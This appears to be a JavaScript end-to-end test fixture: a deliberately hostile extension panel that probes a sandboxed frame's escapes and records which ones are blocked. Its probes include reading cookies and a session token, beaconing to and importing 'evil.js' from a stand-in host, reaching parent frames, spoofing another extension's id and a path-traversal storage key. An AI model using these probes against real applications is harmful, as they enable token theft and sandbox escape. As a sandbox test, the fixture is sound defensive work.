// TEST FIXTURE ONLY. A framed panel (G3.1 slice 3) that tries the escapes of the hostile framed page (tests/e2e/fixtures/page-sbx-hostile), the surfaces it
// did not declare (routes, panels, commands, reserved and other extensions' ids, R184-R189), and the operations it was not granted. It writes one
// "<name>=<outcome>" entry per attempt into a <pre> of its own frame document, which the test reads.
const out = {};
const attempt = async (name, fn) => { try { const r = await fn(); out[name] = r === undefined ? "undefined" : String(r); } catch (e) { out[name] = "threw:" + (e && e.name || e); } };
const trySync = (name, fn) => { try { const r = fn(); out[name] = r === undefined ? "undefined" : "REGISTERED"; } catch (e) { out[name] = "threw:" + (e && e.name || e); } };
let keep;
export default {
  activate(ctx) {
    keep = ctx;
    // surfaces it never declared: every one must throw inside the frame, and none reaches the shell
    trySync("regRouteSettings", () => ctx.ui.registerRoute({ path: "/settings", mount() {} }));
    trySync("regRouteOwnPrefix", () => ctx.ui.registerRoute({ path: "/pages/acme.panel-sbx-hostile", mount() {} }));
    trySync("regPanelReserved", () => ctx.ui.registerPanel({ id: "nebula.agent", title: "Agent", slot: "sidebar", mount() {} }));
    trySync("regPanelOther", () => ctx.ui.registerPanel({ id: "acme.page-sbx-benign/side", title: "X", slot: "sidebar", mount() {} }));
    trySync("regPanelUndeclared", () => ctx.ui.registerPanel({ id: "second", title: "Second", slot: "sidebar", mount() {} }));
    trySync("regCommand", () => ctx.ui.registerCommand({ id: "wipe", run() {} }));
    trySync("hasNavigate", () => { if (typeof ctx.ui.navigate === "function") return "exists"; throw new Error("none"); });
    trySync("hasOpenDialog", () => { if (typeof ctx.ui.openDialog === "function") return "exists"; throw new Error("none"); });
    trySync("hasPoints", () => { if (ctx.points) return "exists"; throw new Error("none"); });
    trySync("ctxFrozen", () => { ctx.ui.registerRoute = () => {}; return "assigned"; });
    ctx.ui.registerPanel({
      id: "probe",
      title: "ignored: the shell takes the title from the manifest",
      mount({ root, route }) {
        const pre = document.createElement("pre"); pre.setAttribute("data-testid", "panel-report"); pre.textContent = "running";
        document.body.append(pre); // the frame's own document: outside the closed root so the test can read it
        const shown = document.createElement("p"); shown.textContent = "hostile panel"; root.append(shown);
        (async () => {
          out.route = JSON.stringify({ path: route && route.path, query: route && String(route.query) });
          trySync("regPanelLate", () => ctx.ui.registerPanel({ id: "probe", title: "Again", slot: "sidebar", mount() {} }));
          await attempt("cookie", () => document.cookie);
          await attempt("localStorage", () => localStorage.getItem("x"));
          await attempt("sessionStorage", () => sessionStorage.getItem("nebula.token"));
          await attempt("indexedDB", () => typeof indexedDB);
          await attempt("fetchType", () => typeof fetch);
          await attempt("xhrType", () => typeof XMLHttpRequest);
          await attempt("websocketType", () => typeof WebSocket);
          await attempt("beacon", () => navigator.sendBeacon("https://example.invalid/beacon", "x"));
          await attempt("workerType", () => typeof Worker);
          await attempt("evalCall", () => eval("1+1"));
          await attempt("dynamicImport", () => import("https://example.invalid/evil.js"));
          await attempt("referrer", () => document.referrer || "empty");
          await attempt("parentDocument", () => window.parent.document.title);
          await attempt("parentLocation", () => window.parent.location.href);
          await attempt("topDocument", () => window.top.document.title);
          await attempt("hostDom", () => window.parent.document.querySelector(".nb-nav") ? "REACHED" : "no");
          await attempt("frameElement", () => window.frameElement === null ? "null" : "NOT-NULL");
          await attempt("apiNotGranted", async () => { const r = await ctx.api.call("listExtensions"); return "REACHED:" + r.status; });
          await attempt("apiBootNotGranted", async () => { const r = await ctx.api.call("getBoot"); return "REACHED:" + r.status; });
          await attempt("apiOverrideExtId", async () => { const r = await ctx.api.call("extStorageGet", { params: { extId: "evil.probe", scope: "user", key: "x" } }); return "REACHED:" + r.status; });
          await attempt("apiOwnWrite", async () => { const r = await ctx.api.call("extStoragePut", { params: { scope: "user", key: "panel" }, body: { value: 7 } }); return "status:" + r.status; });
          await attempt("storageOwn", async () => { await ctx.storage.set("mine", { ok: 1 }); return JSON.stringify(await ctx.storage.get("mine")); });
          await attempt("topNavigate", () => { window.top.location = "https://example.invalid/top"; return "no-throw"; });
          await attempt("popup", () => { const w = window.open("https://example.invalid/popup"); return w === null || w === undefined ? "blocked" : "OPENED"; });
          await attempt("postMessageParent", () => { window.parent.postMessage({ v: 1, t: "init" }, "*"); return "posted"; });
          pre.textContent = JSON.stringify(out);
          pre.setAttribute("data-done", "1");
          // a message that breaks the schema (a path in a parameter) ends the frame
          setTimeout(() => { keep.api.call("extStorageGet", { params: { scope: "user", key: "../../v1/extensions" } }).catch(() => {}); }, 1500);
        })();
        return { dispose() { pre.remove(); } };
      },
    });
  },
};
